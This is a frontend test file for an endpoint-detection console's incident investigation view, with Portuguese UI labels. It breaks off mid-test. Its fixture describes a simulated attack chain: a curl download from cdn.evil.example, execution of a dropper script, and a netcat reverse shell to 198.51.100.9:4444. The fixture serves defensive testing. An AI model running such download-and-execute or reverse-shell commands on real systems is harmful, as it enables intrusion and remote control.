import { createHash } from 'node:crypto';
import { screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { IncidentStory, StoryDetection, StoryNode } from '../../api/story';
import { alertFixture } from '../../test/fixtures';
import { installFetch, json, sessionRoutes } from '../../test/mockFetch';
import { renderApp } from '../../test/render';
import { identityText, storyIssues, storyOrder } from './IncidentStoryPage';
import { ancestryText, revealPlan, treeReasonText } from './StoryExplorer';
import { framePath } from './StoryGraph';
import { resolveSelection } from './StoryInspector';
import {
  ALL_FILTERS,
  artifactId,
  basename,
  buildGraph,
  elapsed,
  evidenceOf,
  fileActionLabel,
  isProcessGuid,
  processId,
  processLabel,
  toggleKey,
  treeExtent,
  type GNode,
  type GraphOptions,
} from './storyGraphModel';
import { isPrivateAddress, processSignals } from './storySignals';
import { buildTimeline, offset } from './storyTimelineModel';

const B = '5e6f7a8b';
const G = {
  systemd: `${B}:1:1`,
  sshd: `${B}:650:5`,
  bash: `${B}:700:10`,
  curl: `${B}:910:99000`,
  sh: `${B}:915:99010`,
  py: `${B}:930:99020`,
  nc: `${B}:940:99030`,
};
const empty = { items: [], total: 0, truncated: false };

function node(o: Partial<StoryNode>): StoryNode {
  return {
    guid: G.bash,
    parent_guid: G.sshd,
    relation: 'root',
    level: 0,
    source: 'telemetry',
    link_to_parent: 'guid',
    pid: 700,
    ppid: 650,
    path: '/usr/bin/bash',
    cmdline: 'bash -i',
    uid: '1000',
    user: 'ana',
    start: '2026-11-19T12:02:11Z',
    end: '2026-11-20T01:01:00Z',
    end_reason: 'window',
    event_id: 'e1',
    execs: 1,
    files: empty,
    network: empty,
    dns: empty,
    detections: empty,
    observations: empty,
    prevalence: { sha256: null, path: null, cmdline: null },
    ...o,
  };
}

function det(o: Partial<StoryDetection>): StoryDetection {
  return {
    event_id: 'd0',
    observed_at: '2026-11-19T18:40:12Z',
    link: 'guid',
    external_id: 'x',
    name: 'Shell interativo com rede',
    severity: 'medium',
    policy_id: 'OEDR-NET-0012',
    rule_id: 'OEDR-NET-0012',
    threat_source: 'rules',
    mitre: ['T1059.004'],
    sha256: '',
    exe: '/usr/bin/bash',
    cmdline: '',
    confidence: '',
    alert_id: 'a19',
    alert_status: 'resolved',
    trigger: false,
    outside_window: false,
    ...o,
  };
}

const file = (id: string, action: string, path: string) => ({
  event_id: id,
  observed_at: '2026-11-19T19:00:31Z',
  link: 'pid_window' as const,
  exe: '/usr/bin/bash',
  exe_match: true,
  action,
  target_path: path,
  dest_path: '',
  count: 1,
});

const conn = (id: string, address: string, port: number, exe: string) => ({
  event_id: id,
  observed_at: '2026-11-19T19:00:30Z',
  link: 'pid_window' as const,
  exe,
  exe_match: true,
  direction: 'out',
  protocol: 'tcp',
  remote_address: address,
  remote_port: port,
  local_port: 51022,
  sni: '',
  count: 1,
  bytes_sent: 812,
  bytes_received: 48211,
});

function story(overrides: Partial<IncidentStory> = {}): IncidentStory {
  return {
    device_id: 'd1',
    hostname: 'srv-web-03',
    alert: { id: 'a20', title: 'Download e execução', severity: 'high', confidence: 'high', status: 'new', observed_at: '2026-11-19T19:01:00Z', event_id: 'det-1', chain: null },
    root: G.bash,
    found: true,
    window: { from: '2026-11-19T13:01:00Z', to: '2026-11-20T01:01:00Z', anchor: 'alert', anchor_at: '2026-11-19T19:01:00Z' },
    before_window: false,
    trigger: { event_id: 'det-1', observed_at: '2026-11-19T19:01:00Z', node: G.bash, source: 'telemetry', in_window: true, reason: null },
    prevalence_window: { from: '2026-10-20T19:01:00Z', to: '2026-11-19T19:01:00Z' },
    limits: { ancestors: 16, depth: 4, nodes: 150, window_hours: 6, items: 20, prevalence_days: 30 },
    truncated: { ancestors: false, nodes: false, depth: false, items: false },
    nodes: [
      node({ guid: G.systemd, parent_guid: '', relation: 'ancestor', level: -2, source: 'lineage', pid: 1, ppid: 0, path: '/usr/lib/systemd/systemd', cmdline: '/sbin/init', user: 'root', uid: '0', start: null, end: null }),
      node({ guid: G.sshd, parent_guid: G.systemd, relation: 'ancestor', level: -1, pid: 650, ppid: 1, path: '/usr/sbin/sshd', cmdline: 'sshd: ana [priv]', user: 'root', uid: '0', start: '2026-11-19T11:01:00Z' }),
      node({
        detections: {
          items: [det({}), det({ event_id: 'det-1', observed_at: '2026-11-19T19:01:00Z', name: 'Download e execução', severity: 'high', confidence: 'high', policy_id: 'OEDR-BHV-0002', rule_id: 'OEDR-BHV-0002', mitre: ['T1105'], sha256: 'ef'.repeat(32), alert_id: 'a20', alert_status: 'new', trigger: true })],
          total: 2,
          truncated: false,
        },
        files: { items: [file('f1', 'write', '/tmp/dropper.sh'), file('f2', 'chmod', '/tmp/dropper.sh')], total: 2, truncated: false },
        prevalence: { sha256: { value: 'ef'.repeat(32), hosts: 41, occurrences: 9120 }, path: { value: '/usr/bin/bash', hosts: 41, occurrences: 9120 }, cmdline: { value: 'bash -i', hosts: 3, occurrences: 5 } },
      }),
      node({
        guid: G.curl, parent_guid: G.bash, relation: 'descendant', level: 1, pid: 910, ppid: 700, path: '/usr/bin/curl', cmdline: 'curl -o /tmp/dropper.sh https://cdn.evil.example/d.sh', start: '2026-11-19T19:00:29Z',
        network: { items: [conn('n1', '203.0.113.44', 443, '/usr/bin/curl')], total: 1, truncated: false },
        dns: { items: [{ event_id: 'q1', observed_at: '2026-11-19T19:00:29Z', link: 'pid_window', exe: '/usr/bin/curl', exe_match: true, query: 'cdn.evil.example', query_type: 'A', resolver: '', count: 1 }], total: 1, truncated: false },
      }),
      node({
        guid: G.sh, parent_guid: G.bash, relation: 'descendant', level: 1, pid: 915, ppid: 700, path: '/bin/sh', cmdline: 'sh /tmp/dropper.sh', start: '2026-11-19T19:00:58Z',
        files: { items: [file('g1', 'write', '/var/www/a.bin'), file('g2', 'delete', '/var/www/b.bin')], total: 73, truncated: true },
      }),
      node({
        guid: G.py, parent_guid: G.sh, relation: 'descendant', level: 2, pid: 930, ppid: 915, path: '/tmp/.x/python3', cmdline: '/tmp/.x/python3 -c x', user: 'root', uid: '0', groupname: 'wheel', start: '2026-11-19T19:01:20Z', execs: 2,
        prevalence: { sha256: null, path: { value: '/tmp/.x/python3', hosts: 1, occurrences: 1 }, cmdline: { value: 'x', hosts: 1, occurrences: 1 } },
      }),
      node({
        guid: G.nc, parent_guid: G.py, relation: 'descendant', level: 3, pid: 940, ppid: 930, path: '/usr/bin/nc', cmdline: 'nc -e /bin/sh 198.51.100.9 4444', user: 'root', uid: '0', start: '2026-11-19T19:01:44Z',
        network: { items: [conn('n2', '198.51.100.9', 4444, '/usr/bin/nc')], total: 1, truncated: false },
        detections: { items: [det({ event_id: 'd9', name: 'Shell reverso', severity: 'critical', alert_id: 'a21', alert_status: 'new' })], total: 1, truncated: false },
      }),
    ],
    ...overrides,
  };
} // prettier-ignore

const options = (o: Partial<GraphOptions> = {}): GraphOptions => ({ mode: 'path', activity: 'actor', filters: ALL_FILTERS, toggled: new Set(), ...o });
const ids = (nodes: GNode[]) => nodes.map((n) => n.id);
const centre = (n: GNode) => n.y + n.h / 2;

function overlaps(a: GNode, b: GNode): boolean {
  return a.x < b.x + b.w && b.x < a.x + a.w && a.y < b.y + b.h && b.y < a.y + a.h;
}

describe('grafo da detecção: o modelo', () => {
  it('keeps the chain and the selected child visible without expanding a dense branch', () => {
    const sample = story();
    const extra = Array.from({ length: 25 }, (_, i) => node({
      guid: `child-${i}`, parent_guid: G.bash, path: '/usr/bin/journalctl', pid: 800 + i, relation: 'descendant',
    }));
    sample.nodes = [...sample.nodes, ...extra];
    const selected = extra[8].guid;
    const layout = buildGraph(sample, options({ mode: 'full', revealedBranch: new Set([selected]) }));
    expect(layout.byId.get(processId(G.bash))).toMatchObject({ grouped: true, onPath: true });
    expect(layout.byId.has(processId(selected))).toBe(true);
    expect(layout.byId.has(processId(extra[7].guid))).toBe(false);
    expect(layout.path).toContain(artifactId(G.bash, 'trigger'));
    expect(buildGraph(sample, options({ mode: 'full' })).byId.has(processId(extra[7].guid))).toBe(true);
  });

  it('the path reading shows only the chain to the detection, numbered, in one straight line', () => {
    const g = buildGraph(story(), options());
    expect(ids(g.nodes.filter((n) => n.kind === 'process'))).toEqual([processId(G.systemd), processId(G.sshd), processId(G.bash)]);
    expect(g.path).toEqual([processId(G.systemd), processId(G.sshd), processId(G.bash), artifactId(G.bash, 'trigger')]);
    expect(g.path.map((id) => g.byId.get(id)!.step)).toEqual([1, 2, 3, 4]);
    expect(new Set(g.path.map((id) => centre(g.byId.get(id)!))).size).toBe(1);
    expect([g.first, g.actor, g.trigger]).toEqual([processId(G.systemd), processId(G.bash), artifactId(G.bash, 'trigger')]);
    // what the process of the detection did hangs on it, one node per kind; its children wait behind a counter
    expect(ids(g.nodes.filter((n) => n.kind === 'artifact'))).toEqual([
      artifactId(G.bash, 'trigger'),
      artifactId(G.bash, 'detections'),
      artifactId(G.bash, 'files'),
    ]);
    const actor = g.byId.get(processId(G.bash))!;
    expect(actor.kind === 'process' && [actor.role, actor.children, actor.childrenShown, actor.severity]).toEqual(['actor', 2, false, 'high']);
    expect(g.byId.get(processId(G.systemd))).toMatchObject({ role: 'first', onPath: true });
    // an association is never drawn like an observed link
    const edge = (to: string) => g.edges.find((e) => e.to === to)!;
    expect(edge(artifactId(G.bash, 'files'))).toMatchObject({ weak: true, evidence: 'associated', label: 'arquivos associados', onPath: false });
    expect(edge(artifactId(G.bash, 'trigger'))).toMatchObject({ weak: false, evidence: 'observed', label: 'disparou', onPath: true });
    expect(edge(processId(G.bash))).toMatchObject({ weak: false, label: 'iniciou +1 h 01 min', onPath: true });
    expect(edge(processId(G.sshd)).label).toBe('iniciou'); // systemd's start is unknown: no made-up interval
  });

  it('a group is observed, associated or mixed by what its listed items say; never observed because one item is', () => {
    expect(evidenceOf(['guid', 'guid'])).toEqual({ evidence: 'observed', tally: { observed: 2, associated: 0, alert: 0 } });
    expect(evidenceOf(['pid_window'])).toMatchObject({ evidence: 'associated' });
    expect(evidenceOf(['alert'])).toMatchObject({ evidence: 'alert' });
    expect(evidenceOf(['guid', 'pid_window', 'pid_window'])).toEqual({ evidence: 'mixed', tally: { observed: 1, associated: 2, alert: 0 } });
    const s = story();
    s.nodes = s.nodes.map((n) =>
      n.guid === G.bash ? { ...n, files: { ...n.files, items: [{ ...n.files.items[0]!, link: 'guid' as const }, n.files.items[1]!] } } : n,
    );
    const g = buildGraph(s, options());
    const files = g.byId.get(artifactId(G.bash, 'files'))!;
    expect(files).toMatchObject({ evidence: 'mixed', weak: true, tally: { observed: 1, associated: 1, alert: 0 } });
    // a mixed group has no verb: "gravou" would say the process did all of it
    expect(g.edges.find((e) => e.to === files.id)).toMatchObject({ evidence: 'mixed', label: 'arquivos' });
    // every file named by the process: the verb comes back
    s.nodes = s.nodes.map((n) => (n.guid === G.bash ? { ...n, files: { ...n.files, items: n.files.items.map((f) => ({ ...f, link: 'guid' as const })) } } : n));
    const all = buildGraph(s, options());
    expect(all.edges.find((e) => e.to === artifactId(G.bash, 'files'))).toMatchObject({ evidence: 'observed', label: 'arquivos' });
  });

  it('a trigger rebuilt from the console alert is the detection record, drawn apart from telemetry', () => {
    const s = story({ trigger: { event_id: 'det-1', observed_at: '2026-11-19T19:01:00Z', node: G.bash, source: 'alert', in_window: true, reason: 'not_in_telemetry' } });
    s.nodes = s.nodes.map((n) =>
      n.guid === G.bash ? { ...n, detections: { ...n.detections, items: n.detections.items.map((d) => (d.trigger ? { ...d, link: 'alert' as const } : d)) } } : n,
    );
    const g = buildGraph(s, options());
    expect(g.byId.get(artifactId(G.bash, 'trigger'))).toMatchObject({ evidence: 'alert', weak: true, sub: 'registro da detecção' });
    expect(g.edges.find((e) => e.to === artifactId(G.bash, 'trigger'))).toMatchObject({ evidence: 'alert' });
    const t = buildTimeline(s);
    expect(t.events.find((e) => e.kind === 'trigger')).toMatchObject({ link: 'alert', weak: true });
  });

  it('opening a branch in the path reading, and closing one in the full reading', () => {
    const opened = buildGraph(story(), options({ toggled: new Set([toggleKey(G.bash)]) }));
    expect(ids(opened.nodes)).toContain(processId(G.curl));
    expect(ids(opened.nodes)).not.toContain(processId(G.py)); // one level at a time
    const full = buildGraph(story(), options({ mode: 'full' }));
    expect(full.nodes.filter((n) => n.kind === 'process')).toHaveLength(7);
    const closed = buildGraph(story(), options({ mode: 'full', toggled: new Set([toggleKey(G.sh)]) }));
    expect(ids(closed.nodes)).not.toContain(processId(G.py));
    expect(ids(closed.nodes)).not.toContain(processId(G.nc));
    expect(closed.byId.get(processId(G.sh))).toMatchObject({ children: 1, childrenShown: false });
  });

  it('no two nodes ever overlap, whatever is drawn', () => {
    for (const o of [
      options(),
      options({ mode: 'full' }),
      options({ mode: 'full', activity: 'all' }),
      options({ mode: 'full', activity: 'none' }),
      options({ activity: 'all', toggled: new Set([toggleKey(G.bash), toggleKey(G.sh), toggleKey(G.py)]) }),
    ]) {
      const g = buildGraph(story(), o);
      for (const a of g.nodes) for (const b of g.nodes) if (a.id < b.id) expect(overlaps(a, b), `${a.id} × ${b.id}`).toBe(false);
      expect(g.width).toBeGreaterThan(Math.max(...g.nodes.map((n) => n.x + n.w)));
      expect(g.height).toBeGreaterThan(Math.max(...g.nodes.map((n) => n.y + n.h)));
      expect(Math.min(...g.nodes.map((n) => n.y))).toBeGreaterThanOrEqual(0);
    }
  });

  it('activity and filters decide which artifacts become nodes; one item shows its own value', () => {
    const all = buildGraph(story(), options({ mode: 'full', activity: 'all' }));
    expect(all.byId.get(artifactId(G.curl, 'network'))).toMatchObject({ label: '203.0.113.44:443', weak: true, evidence: 'associated' });
    expect(all.edges.find((e) => e.to === artifactId(G.curl, 'network'))).toMatchObject({ label: 'conexão associada' });
    expect(all.byId.get(artifactId(G.curl, 'dns'))).toMatchObject({ label: 'cdn.evil.example' });
    expect(all.byId.get(artifactId(G.sh, 'files'))).toMatchObject({ label: '73 arquivos', total: 73 });
    expect(all.byId.get(artifactId(G.nc, 'detections'))).toMatchObject({ label: 'Shell reverso', severity: 'critical' });
    expect(all.byId.get(artifactId(G.bash, 'detections'))).toMatchObject({ label: 'Shell interativo com rede', total: 1 }); // not the trigger
    const noFiles = buildGraph(story(), options({ mode: 'full', activity: 'all', filters: { ...ALL_FILTERS, files: false } }));
    expect(ids(noFiles.nodes).some((id) => id.startsWith('a:files:'))).toBe(false);
    const none = buildGraph(story(), options({ mode: 'full', activity: 'none' }));
    expect(ids(none.nodes.filter((n) => n.kind === 'artifact'))).toEqual([artifactId(G.bash, 'trigger')]); // the trigger is never filtered out
  });

  it('a story opened on a parent of the alerted process follows the chain down to it', () => {
    const upper = story({ root: G.sshd });
    upper.nodes = upper.nodes.map((n) =>
      n.guid === G.sshd ? { ...n, relation: 'root', level: 0 } : n.guid === G.bash ? { ...n, relation: 'descendant', level: 1 } : n.guid === G.systemd ? { ...n, level: -1 } : n,
    );
    const g = buildGraph(upper, options());
    expect(g.path).toEqual([processId(G.systemd), processId(G.sshd), processId(G.bash), artifactId(G.bash, 'trigger')]);
    expect(g.actor).toBe(processId(G.bash));
    expect(g.byId.get(processId(G.bash))).toMatchObject({ role: 'actor', step: 3 });
  });

  it('an empty story is an empty graph, and a story without a detection has no trigger', () => {
    expect(buildGraph(story({ found: false, nodes: [] }), options()).nodes).toEqual([]);
    const plain = story({ alert: null, trigger: null });
    plain.nodes = plain.nodes.map((n) => ({ ...n, detections: { ...n.detections, items: n.detections.items.map((d) => ({ ...d, trigger: false })) } }));
    const g = buildGraph(plain, options());
    expect(g.trigger).toBeNull();
    expect(g.byId.get(artifactId(G.bash, 'detections'))).toMatchObject({ total: 2, label: '2 outras detecções' });
  });

  it('helpers: names, elapsed time, file verbs, selections', () => {
    expect([basename('/usr/bin/nc'), basename('C:\\t\\x.exe'), basename('init'), basename('')]).toEqual(['nc', 'x.exe', 'init', '']);
    expect(elapsed('2026-11-19T12:00:00Z', '2026-11-19T12:00:58Z')).toBe('+58 s');
    expect(elapsed('2026-11-19T12:00:00Z', '2026-11-19T19:02:00Z')).toBe('+7 h 02 min');
    expect(elapsed('2026-11-17T12:00:00Z', '2026-11-19T16:00:00Z')).toBe('+2 d 4 h');
    expect([elapsed(null, '2026-11-19T12:00:00Z'), elapsed('2026-11-19T12:00:01Z', '2026-11-19T12:00:00Z')]).toEqual(['', '']);
    expect([fileActionLabel('write'), fileActionLabel('unlink'), fileActionLabel('truncate')]).toEqual(['gravou', 'removeu', 'truncate']);
    const s = story();
    expect(resolveSelection(s, processId(G.py))).toMatchObject({ type: 'process' });
    expect(resolveSelection(s, artifactId(G.sh, 'files'))).toMatchObject({ type: 'group', kind: 'files' });
    expect(resolveSelection(s, artifactId(G.bash, 'trigger'))).toMatchObject({ type: 'trigger' });
    expect([resolveSelection(s, 'p:nope'), resolveSelection(s, artifactId(G.sh, 'trigger')), resolveSelection(s, null)]).toEqual([null, null, null]);
  });
});

describe('pistas de um processo', () => {
  it('reads what is worth a first look from the story itself', () => {
    const s = story();
    const keys = (guid: string) => processSignals(s.nodes.find((n) => n.guid === guid)!).map((x) => x.key);
    expect(keys(G.py)).toEqual(['writable-dir', 'rare-image', 'rare-cmdline', 'dual-use', 'privileged', 'execs']);
    expect(keys(G.nc)).toEqual(['dual-use', 'privileged', 'external']);
    expect(keys(G.systemd)).toEqual(['privileged', 'lineage']);
    expect(keys(G.bash)).toEqual(['dual-use']); // seen on 41 hosts: neither rare nor privileged
  });

  it('tells private addresses from external ones', () => {
    expect(['10.0.0.1', '172.20.1.1', '192.168.1.1', '127.0.0.1', '169.254.1.1', '::1', 'fe80::1', 'fd00::1'].every(isPrivateAddress)).toBe(true);
    expect(['203.0.113.44', '172.32.0.1', '8.8.8.8', '2001:db8::1', 'evil.example'].some(isPrivateAddress)).toBe(false);
  });
});

describe('aba Investigação da detecção', () => {
  function routes(extra: Parameters<typeof installFetch>[0] = [], caseId: string | null = null) {
    const detail = { ...alertFixture(20, { summary: { pid: 700, exe: '/usr/bin/bash', process_guid: G.bash } }), case_id: caseId, notes: [], history: [], raw: {}, context: null };
    return installFetch([
      ...extra,
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20', () => json(200, detail)],
      ['GET', '/api/alerts/a20/incident-story', () => json(200, story())],
    ]);
  }

  it('opens on the chain to the detection with the event that fired in the inspector', async () => {
    const user = userEvent.setup();
    routes();
    renderApp('/alerts/a20');
    await user.click(await screen.findByRole('tab', { name: 'Investigação' }));
    const strip = await screen.findByRole('list', { name: 'Caminho até a detecção' });
    expect(within(strip).getByText('Primeiro processo observado')).toBeInTheDocument();
    expect(within(strip).getByText('systemd')).toBeInTheDocument();
    expect(within(strip).getByText('Processo da detecção')).toBeInTheDocument();
    const graph = screen.getByRole('group', { name: 'Grafo da detecção' });
    expect(within(graph).getByRole('button', { name: /^Processo bash, PID 700, usuário ana, processo da detecção/ })).toBeInTheDocument();
    expect(within(graph).queryByRole('button', { name: /^Processo curl/ })).not.toBeInTheDocument();
    const inspector = screen.getByRole('complementary', { name: 'Detalhes do item selecionado' });
    expect(within(inspector).getByText('Evento que abriu a investigação')).toBeInTheDocument();
    expect(within(inspector).getByText('OEDR-BHV-0002')).toBeInTheDocument();
    expect(within(inspector).getByRole('link', { name: 'T1105' })).toHaveAttribute('href', '/alerts?status=&mitre=T1105');
    expect(within(inspector).getByRole('link', { name: 'caçar na frota' })).toHaveAttribute(
      'href',
      `/investigation?tab=ioc&type=sha256&value=${'ef'.repeat(32)}`,
    );
    // the legend names only the kinds of link drawn, with how many edges each holds
    const legend = screen.getByLabelText('Legenda das ligações do grafo');
    expect(legend).toHaveTextContent('Observado (4): a linha traz o GUID do processo');
    expect(legend).toHaveTextContent('Associado (1): só PID e horário coincidem com a vida do processo');
    expect(legend).not.toHaveTextContent('Misto');
    expect(legend).not.toHaveTextContent('Registro da detecção');
    expect(screen.getByText('7 processos (4 fora do caminho) · 3 no grafo')).toBeInTheDocument();
  });

  it('without the process, what is known stays on screen with the ways to keep looking', async () => {
    const user = userEvent.setup();
    const missing = story({
      found: false,
      nodes: [],
      trigger: { event_id: 'det-1', observed_at: '2026-11-19T19:01:00Z', node: null, source: 'alert', in_window: true, reason: 'process_not_found' },
    });
    const detail = { ...alertFixture(20, { summary: { pid: 700, exe: '/usr/bin/bash', process_guid: G.bash } }), case_id: null, notes: [], history: [], raw: {}, context: null };
    const mock = installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20', () => json(200, detail)],
      ['GET', '/api/alerts/a20/incident-story', () => json(200, missing)],
    ]);
    renderApp('/alerts/a20?tab=investigation');
    expect(await screen.findByText('Processo não encontrado')).toBeInTheDocument();
    expect(screen.getByText(/não há processos para desenhar/)).toBeInTheDocument();
    expect(screen.getByText(/registro da detecção \(sem linha na telemetria\)/)).toBeInTheDocument();
    expect(screen.getByText('Janela consultada')).toBeInTheDocument();
    expect(screen.getAllByText('srv-web-03').length).toBeGreaterThan(0);
    expect(screen.getByRole('link', { name: 'Eventos próximos ao disparo' })).toHaveAttribute('href', '/investigation/events/det-1/related');
    const events = screen.getByRole('link', { name: 'Eventos do dispositivo na janela' }).getAttribute('href')!;
    const q = new URLSearchParams(events.split('?')[1]);
    expect([q.get('tab'), q.get('device_id'), q.get('range'), q.get('from'), q.get('to'), q.get('run')]).toEqual([
      'events', 'd1', 'custom', '2026-11-19T13:01:00Z', '2026-11-20T01:01:00Z', '1',
    ]); // prettier-ignore
    await user.click(screen.getByRole('button', { name: 'Ampliar a janela para 24 h' }));
    await waitFor(() => expect(mock.to('GET', '/api/alerts/a20/incident-story').at(-1)?.query.get('window_h')).toBe('24'));
  });

  it('a process shows its hints, identity and pivots; its activity opens as a list with how each item is tied', async () => {
    const user = userEvent.setup();
    routes();
    renderApp(`/alerts/a20?tab=investigation&mode=full&node=${encodeURIComponent(processId(G.py))}`);
    const inspector = await screen.findByRole('complementary', { name: 'Detalhes do item selecionado' });
    const hints = within(inspector).getByRole('list', { name: 'Pistas deste processo' });
    expect(within(hints).getByText('Executável em diretório temporário')).toBeInTheDocument();
    expect(within(hints).getByText('Execução como root')).toBeInTheDocument();
    expect(inspector).not.toHaveTextContent('acesso total');
    expect(within(inspector).getByLabelText('Linha de comando')).toHaveTextContent('/tmp/.x/python3 -c x');
    // the exec's own account and group; no hash anywhere says why and where to read it live
    expect(within(inspector).getByText('Grupo').nextElementSibling).toHaveTextContent('wheel');
    expect(within(inspector).queryByText('SHA-256')).not.toBeInTheDocument();
    expect(inspector).toHaveTextContent('Processos em execução (detalhado)');
    expect(within(inspector).getByRole('button', { name: 'sh (PID 915)' })).toBeInTheDocument();
    expect(within(inspector).getByRole('link', { name: 'Eventos deste processo' })).toHaveAttribute(
      'href',
      expect.stringContaining('f=process_guid%7Eeq%7E'),
    );
    expect(within(inspector).getByRole('link', { name: 'Abrir a história a partir deste processo' })).toHaveAttribute(
      'href',
      expect.stringContaining('alert=a20'),
    );
    // "iniciado por" walks to the parent; the parent's file counter opens the list
    await user.click(within(inspector).getByRole('button', { name: 'sh (PID 915)' }));
    const graph = screen.getByRole('group', { name: 'Grafo da detecção' });
    await user.click(within(graph).getByRole('button', { name: '73 arquivos de sh' }));
    const files = within(inspector).getByRole('list', { name: '73 arquivos' });
    expect(within(files).getAllByText('associado')).toHaveLength(2);
    expect(within(inspector).getByRole('note')).toHaveTextContent('Associado · 2 associados por PID e horário (entre os 2 listados)');
    expect(within(files).getByText('removeu')).toBeInTheDocument();
    expect(within(files).getAllByRole('link', { name: 'caçar caminho' })[0]).toHaveAttribute(
      'href',
      '/investigation?tab=ioc&type=path&value=%2Fvar%2Fwww%2Fa.bin',
    );
    expect(within(inspector).getByText(/o que não prova autoria/)).toBeInTheDocument();
    expect(inspector).not.toHaveTextContent('não manda o guid');
    expect(within(inspector).getByRole('status')).toHaveTextContent('Mostrando 2 de 73');
  });

  it('an old Portuguese link (ticket, bookmark) opens the same investigation at its new address', async () => {
    routes();
    const { router } = renderApp(`/alertas/a20?aba=investigacao&modo=completo&no=${processId(G.py)}#grafo`);
    const inspector = await screen.findByRole('complementary', { name: 'Detalhes do item selecionado' });
    expect(within(inspector).getByLabelText('Linha de comando')).toHaveTextContent('/tmp/.x/python3 -c x');
    expect(screen.getByRole('tab', { name: 'Investigação' })).toHaveAttribute('aria-selected', 'true');
    const { pathname, search, hash } = router.state.location;
    expect(pathname).toBe('/alerts/a20');
    expect([...new URLSearchParams(search)]).toEqual([
      ['tab', 'investigation'],
      ['mode', 'full'],
      ['node', processId(G.py)],
    ]);
    expect(hash).toBe('#grafo');
  });

  it('branches open and close, activity can be drawn for every process, filters remove a kind, the list is one click away', async () => {
    const user = userEvent.setup();
    const mock = routes();
    renderApp('/alerts/a20?tab=investigation');
    const graph = await screen.findByRole('group', { name: 'Grafo da detecção' });
    await user.click(within(graph).getByRole('button', { name: 'Mostrar 2 processos iniciados por bash' }));
    expect(within(graph).getByRole('button', { name: /^Processo curl/ })).toBeInTheDocument();
    expect(within(graph).getByRole('button', { name: 'Recolher 2 processos iniciados por bash' })).toHaveAttribute('aria-expanded', 'true');
    await user.click(screen.getByRole('radio', { name: 'Explorar árvore' }));
    expect(within(graph).getByRole('button', { name: /^Processo nc, PID 940, usuário root, 1 detecção, 1 conexão/ })).toBeInTheDocument();
    expect(screen.getByText('7 processos (4 fora do caminho)')).toBeInTheDocument();
    await user.selectOptions(screen.getByLabelText('Atividade no grafo'), 'all');
    expect(within(graph).getByRole('button', { name: /^198\.51\.100\.9:4444, tcp, associação por PID e janela$/ })).toBeInTheDocument();
    await user.click(screen.getByRole('checkbox', { name: /Rede/ }));
    expect(within(graph).queryByRole('button', { name: /^198\.51\.100\.9:4444/ })).not.toBeInTheDocument();
    // arrows walk the tree: from the process of the detection left to its parent
    const bash = within(graph).getByRole('button', { name: /^Processo bash/ });
    bash.focus();
    await user.keyboard('{ArrowLeft}');
    expect(within(graph).getByRole('button', { name: /^Processo sshd/ })).toHaveFocus();
    await user.keyboard('{ArrowRight}');
    expect(bash).toHaveFocus();
    // a cut list asks the story again with the highest item limit
    await user.click(within(graph).getByRole('button', { name: /^73 arquivos, / }));
    await user.click(screen.getByRole('button', { name: 'Listar até 100 por processo' }));
    await waitFor(() => expect(mock.to('GET', '/api/alerts/a20/incident-story').at(-1)?.query.get('items')).toBe('100'));
    await user.click(screen.getByRole('radio', { name: 'Lista' }));
    expect(await screen.findByRole('list', { name: 'História do incidente' })).toBeInTheDocument();
    expect(screen.queryByRole('group', { name: 'Grafo da detecção' })).not.toBeInTheDocument();
  });

  it('the timeline is the same story in time order, and it and the graph select each other', async () => {
    const user = userEvent.setup();
    routes();
    renderApp('/alerts/a20?tab=investigation&mode=full');
    const timeline = await screen.findByRole('list', { name: 'Linha do tempo da investigação' });
    const rows = within(timeline).getAllByRole('button');
    // oldest first; the offset counts from the detection
    expect(rows[0]).toHaveTextContent('sshd (PID 650) iniciou');
    expect(rows[0]).toHaveTextContent('−8 h');
    expect(within(timeline).getByRole('button', { name: /no instante.*Download e execução/ })).toHaveAttribute('aria-current', 'true');
    // an associated connection has no subject: "conexão com", tagged as such
    expect(within(timeline).getByRole('button', { name: /conexão com 198\.51\.100\.9:4444\s?associada a nc.*associado/ })).toBeInTheDocument();
    expect(within(timeline).queryByRole('button', { name: /conectou-se a 198\.51\.100\.9/ })).not.toBeInTheDocument();
    // a line selects its node: the inspector follows, and the process's other lines light up
    await user.click(within(timeline).getByRole('button', { name: /nc \(PID 940\) iniciou/ }));
    const inspector = screen.getByRole('complementary', { name: 'Detalhes do item selecionado' });
    expect(within(inspector).getByRole('heading', { name: 'nc' })).toBeInTheDocument();
    expect(timeline.querySelectorAll('.is-lit')).toHaveLength(3); // its start, its connection, its detection
    // and a node picked in the graph lights its lines here
    await user.click(within(screen.getByRole('group', { name: 'Grafo da detecção' })).getByRole('button', { name: /^Processo curl/ }));
    expect(timeline.querySelectorAll('.is-lit')).toHaveLength(3);
    expect(screen.getByText(/1 lista foi cortada pelo limite de itens por processo/)).toBeInTheDocument();
  });

  it('says what the window could see, and what makes the picture possibly incomplete', async () => {
    const coverage = {
      sources: [
        { source: 'process', rows: 412, first: 'x', last: 'y', retention_days: 90, expired: null },
        { source: 'files', rows: 73, first: 'x', last: 'y', retention_days: 90, expired: 'part' },
        { source: 'network', rows: 0, first: null, last: null, retention_days: 90, expired: null },
        { source: 'dns', rows: 12, first: 'x', last: 'y', retention_days: 90, expired: null },
        { source: 'detections', rows: 3, first: 'x', last: 'y', retention_days: 365, expired: null },
      ],
      agent: {
        as_of: '2026-11-19T19:30:00Z', reported_after_window: false, sensor_degraded: false, datafeed_enabled: true, backlog_seconds: 1500,
        pending_batches: 9, dropped_rows: 0, queue_losses: { queueLostBatches: 3, queueLostItems: 120 }, sensor_lost_samples: 0, sensor_lost_since_last_status: 0,
      },
    };
    installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20/incident-story', () => json(200, story({ coverage } as Partial<IncidentStory>))],
    ]);
    renderApp('/alerts/a20/story');
    const block = await screen.findByRole('region', { name: 'Cobertura da janela' });
    expect(within(block).getByText('412')).toBeInTheDocument();
    expect(within(block).getByText('nenhum evento').closest('li')).toHaveTextContent('Rede nenhum evento');
    expect(block).toHaveTextContent('Parte da janela é anterior à retenção de arquivos (90 dias)');
    expect(block).toHaveTextContent('O agente tem telemetria na fila há 25 min');
    expect(block).toHaveTextContent('3 lotes perdidos (120 itens) desde a criação da fila. É um contador atual do dispositivo, não desta janela');
  });

  it('attaches the investigation to the detection case as evidence, and says what was kept', async () => {
    const user = userEvent.setup();
    const mock = routes(
      [
        [
          'POST',
          '/api/alerts/a20/incident-story/snapshot',
          () =>
            json(201, {
